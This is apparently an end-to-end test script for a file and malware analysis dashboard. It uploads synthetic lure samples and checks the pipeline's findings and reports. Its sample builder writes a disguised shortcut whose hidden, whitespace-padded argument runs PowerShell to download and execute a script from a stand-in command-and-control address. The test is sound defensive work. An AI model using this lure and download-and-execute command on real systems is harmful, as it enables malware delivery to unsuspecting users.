"""
Web end-to-end test for the File / Malware Analysis pipeline.

Starts the real Flask app (same app object `python app.py` serves) on a
private port, then drives it over HTTP exactly like the dashboard does:

  login -> (forced password change) -> POST /api/investigation/start
  (scope FILE, drive SKIP, wait_for_uploads) -> POST /api/upload/file per
  sample -> POST /api/investigation/uploads-complete -> poll /api/status
  while approving every pending HITL card via /api/hitl/approve (SUPERVISED
  mode, i.e. what an analyst clicking Approve does) -> verify topology,
  findings, report downloads and every page.

    python tests/web_e2e_file_analysis.py [--username admin] [--password changeme]
                                          [--new-password X] [--with-binaries] [--keep]

--with-binaries also uploads two PE samples (exercises capa/FLOSS from tools/).
The staging folder it creates in the project root is removed unless --keep.
"""
import argparse
import os
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import time
import zipfile
from pathlib import Path

import requests

REPO = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(REPO))
sys.path.insert(0, str(REPO / "tests"))
import smoke_file_analysis as samples  # noqa: E402

FILE_NODES = [
    "File_Analysis_Father_Agent", "File_Intake_Classifier", "Binary_Analysis_SubMaster", "Document_Script_SubMaster",
    "PeStudio_Static_Triage_Analyzer", "CAPA_Capability_Mapper", "Ghidra_Reverse_Engineering_Agent",
    "Office_Macro_Analyzer", "PDF_Document_Analyzer", "Script_Deobfuscation_Analyzer", "LNK_Container_Analyzer",
    "YARA_Signature_Scanner", "File_Verdict_Correlator",
]


class _Client:
    """requests.Session with a base URL (stdlib-friendly: requests ships with the project's deps)."""

    def __init__(self, base: str):
        self.base, self.s = base, requests.Session()

    def get(self, path, **kw):
        return self.s.get(self.base + path, timeout=60, **kw)

    def post(self, path, **kw):
        return self.s.post(self.base + path, timeout=60, **kw)


def free_port() -> int:
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def build_samples(folder: Path, with_binaries: bool) -> list:
    folder.mkdir(parents=True, exist_ok=True)
    (folder / "update.ps1").write_text(samples.build_ps1(), encoding="utf-8")
    (folder / "update.vbs").write_bytes(samples.VBS_UTF16_NO_BOM)
    (folder / "statement.pdf").write_bytes(samples.build_pdf())
    samples.build_docx(folder / "contract.docx")
    (folder / "report.doc").write_bytes(samples.RTF)
    lnk = samples.build_lnk(r"..\..\..\Windows\System32\cmd.exe",
                            " " * 120 + f"/c powershell -nop -w hidden IEX (iwr http://{samples.C2_IP}/a.ps1)",
                            r"%SystemRoot%\System32\imageres.dll", "LURE-BUILDER")
    (folder / "Invoice.pdf.lnk").write_bytes(lnk)
    with zipfile.ZipFile(folder / "invoice_lure.zip", "w") as z:
        z.writestr("Invoice.lnk", lnk)
        z.writestr("helper.vbs", samples.VBS_UTF16_NO_BOM)
    (folder / "notes.txt").write_text("Quarterly planning notes.\n", encoding="utf-8")
    if with_binaries:
        shutil.copy2(samples.SYS32 / "notepad.exe", folder / "invoice.pdf.exe")
        shutil.copy2(samples.SYS32 / "cmd.exe", folder / "svchost.exe")
    return sorted(folder.iterdir())


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--username", default="admin")
    ap.add_argument("--password", default="changeme")
    ap.add_argument("--new-password", default="SmokeTest-Only-1", help="used only if the server forces a password change")
    ap.add_argument("--with-binaries", action="store_true")
    ap.add_argument("--keep", action="store_true")
    ap.add_argument("--timeout", type=int, default=900)
    args = ap.parse_args()

    failures = []

    def check(cond, msg):
        print(("  [PASS] " if cond else "  [FAIL] ") + msg)
        if not cond:
            failures.append(msg)

    port = free_port()
    log_path = Path(tempfile.gettempdir()) / f"iai_web_e2e_{port}.log"
    server = subprocess.Popen(
        [sys.executable, "-c", f"from app import app; app.run(host='127.0.0.1', port={port}, debug=False, threaded=True)"],
        cwd=str(REPO), stdout=open(log_path, "w", encoding="utf-8"), stderr=subprocess.STDOUT,
        env={**os.environ, "PYTHONIOENCODING": "utf-8"},
    )
    base = f"http://127.0.0.1:{port}"
    staging_dir = None
    try:
        c = _Client(base)
        for _ in range(60):
            try:
                if c.get("/login").status_code == 200:
                    break
            except requests.RequestException:
                time.sleep(1)
        else:
            print(f"server did not start, see {log_path}")
            return 2

        print("[*] Auth")
        r = c.post("/login", data={"username": args.username, "password": args.password})
        check(r.status_code == 200 and "/login" not in str(r.url), f"login as {args.username}")
        if "change-password" in str(r.url):
            r = c.post("/change-password", data={"new_password": args.new_password, "confirm_password": args.new_password})
            check(r.status_code == 200 and "change-password" not in str(r.url), "forced first-run password change")
        c.post("/api/mode", json={"mode": "SUPERVISED"})

        print("[*] Launch (scope FILE, uploads, upload gate)")
        r = c.post("/api/investigation/start", json={"staging_dir": "NEW", "scope": "FILE", "drive_letter": "SKIP",
                                                     "target_folder": "", "context_text": "", "wait_for_uploads": True})
        data = r.json()
        check(data.get("success"), f"investigation started ({data.get('staging_dir')})")
        staging_dir = data["staging_dir"]
        tmp = Path(tempfile.mkdtemp(prefix="iai_web_samples_"))
        files = build_samples(tmp, args.with_binaries)
        time.sleep(3)  # if the gate were missing, intake would already have run on an empty folder
        check(not (REPO / staging_dir / "File_Intake_Manifest.json").exists(), "analysis held until uploads complete")
        for f in files:
            with open(f, "rb") as fh:
                r = c.post("/api/upload/file", data={"category": "ProgramDataList", "staging_dir": staging_dir},
                           files={"file": (f.name, fh)})
            check(r.status_code == 200 and r.json().get("success"), f"upload {f.name}")
        shutil.rmtree(tmp, ignore_errors=True)
        r = c.post("/api/investigation/uploads-complete", json={"staging_dir": staging_dir})
        check(r.status_code == 200 and r.json().get("success"), "upload gate released")

        print("[*] Run (approving every HITL card like an analyst)")
        approved, max_parallel, status = set(), 0, None
        deadline = time.time() + args.timeout
        while time.time() < deadline:
            pending = c.get("/api/hitl/pending").json()["pending"]
            max_parallel = max(max_parallel, len(pending))
            for p in pending:
                if c.post("/api/hitl/approve", json={"agent_name": p["agent_name"]}).json().get("success"):
                    approved.add(p["agent_name"])
            status = c.get("/api/status").json().get("pipeline_status")
            if status in ("COMPLETED", "ERROR"):
                break
            time.sleep(1)
        check(status == "COMPLETED", f"pipeline status COMPLETED (got {status})")
        print(f"      approved {len(approved)} agent card(s); max simultaneously pending: {max_parallel}")

        print("[*] Dashboard data")
        topo = c.get("/api/topology").json()
        states = {n["id"]: n["state"] for n in topo["nodes"]}
        for node in FILE_NODES:
            check(states.get(node) == "BLUE", f"topology node {node} -> {states.get(node)}")
        check("Dynamic_Sandbox_Correlator" not in states, "removed sandbox node absent")
        js = (REPO / "static" / "js" / "app.js").read_text(encoding="utf-8")
        missing = [n["id"] for n in topo["nodes"] if f'"{n["id"]}": {{ x:' not in js]
        check(not missing, f"every topology node has an SVG position in app.js {missing or ''}")
        parents_in_sidebar = all(p in js for p in ('agent.parent === "Binary_Analysis_SubMaster"', 'agent.parent === "Document_Script_SubMaster"'))
        check(parents_in_sidebar, "Agent Control Center groups the new sub-masters' children")

        findings = c.get("/api/findings").json()
        by_agent = {}
        for f in findings["findings"]:
            by_agent[f.get("agent_id")] = by_agent.get(f.get("agent_id"), 0) + 1
        check(findings["total"] > 0, f"findings page has {findings['total']} findings ({findings['counts']})")
        for agent in ("File_Intake_Classifier", "Script_Deobfuscation_Analyzer", "Office_Macro_Analyzer",
                      "PDF_Document_Analyzer", "LNK_Container_Analyzer", "File_Verdict_Correlator"):
            check(by_agent.get(agent, 0) > 0, f"findings from {agent}: {by_agent.get(agent, 0)}")
        agents = c.get("/api/agents").json()
        check(bool(agents), "agent control center data loads")

        print("[*] Reports & pages")
        for name in ("Master_Executive_Intelligence_Report.json", "File_Analysis_Master_Report.json",
                     "Binary_Analysis_Report.json", "Document_Script_Analysis_Report.json", "File_Intake_Manifest.json"):
            r = c.get("/api/investigation/report", params={"staging_dir": staging_dir, "file": name})
            check(r.status_code == 200 and r.content[:1] == b"{", f"download {name}")
        fa = c.get("/api/investigation/report", params={"staging_dir": staging_dir, "file": "File_Analysis_Master_Report.json"}).json()
        check(not fa["sub_agent_errors"], f"no sub-agent errors {fa['sub_agent_errors'] or ''}")
        bad = [v["filepath"] for v in fa["file_verdicts"] if v["verdict"] != "Clean"]
        check(len(bad) >= 6, f"{len(bad)} non-Clean file verdicts")
        check(not any(v["filepath"].endswith("notes.txt") and v["verdict"] != "Clean" for v in fa["file_verdicts"]), "clean text stays Clean")
        llm_errors = [d.get("agent_name") for d in [x for sub in fa["detailed_agent_reports"] for x in (sub.get("report", {}).get("detailed_agent_reports", []) if "report" in sub else [sub])]
                      if (d.get("ai_analysis") or {}).get("llm_error")]
        print(f"      LLM step: {'unreachable for ' + ', '.join(llm_errors) + ' (deterministic results kept)' if llm_errors else 'answered'}")
        for page in ("/", "/topology", "/agents", "/findings", "/iocs", "/help/04-file-malware-analysis"):
            r = c.get(page)
            check(r.status_code == 200, f"page {page} -> {r.status_code}")
        r = c.get("/help/04-file-malware-analysis")
        check("File Verdict Correlator" in r.text, "help article renders the new content")
    finally:
        server.terminate()
        try:
            server.wait(timeout=15)
        except subprocess.TimeoutExpired:
            server.kill()
        if staging_dir and not args.keep:
            shutil.rmtree(REPO / staging_dir, ignore_errors=True)

    print(f"\n{'ALL CHECKS PASSED' if not failures else f'{len(failures)} CHECK(S) FAILED'}  (server log: {log_path})")
    return 0 if not failures else 1


if __name__ == "__main__":
    sys.exit(main())
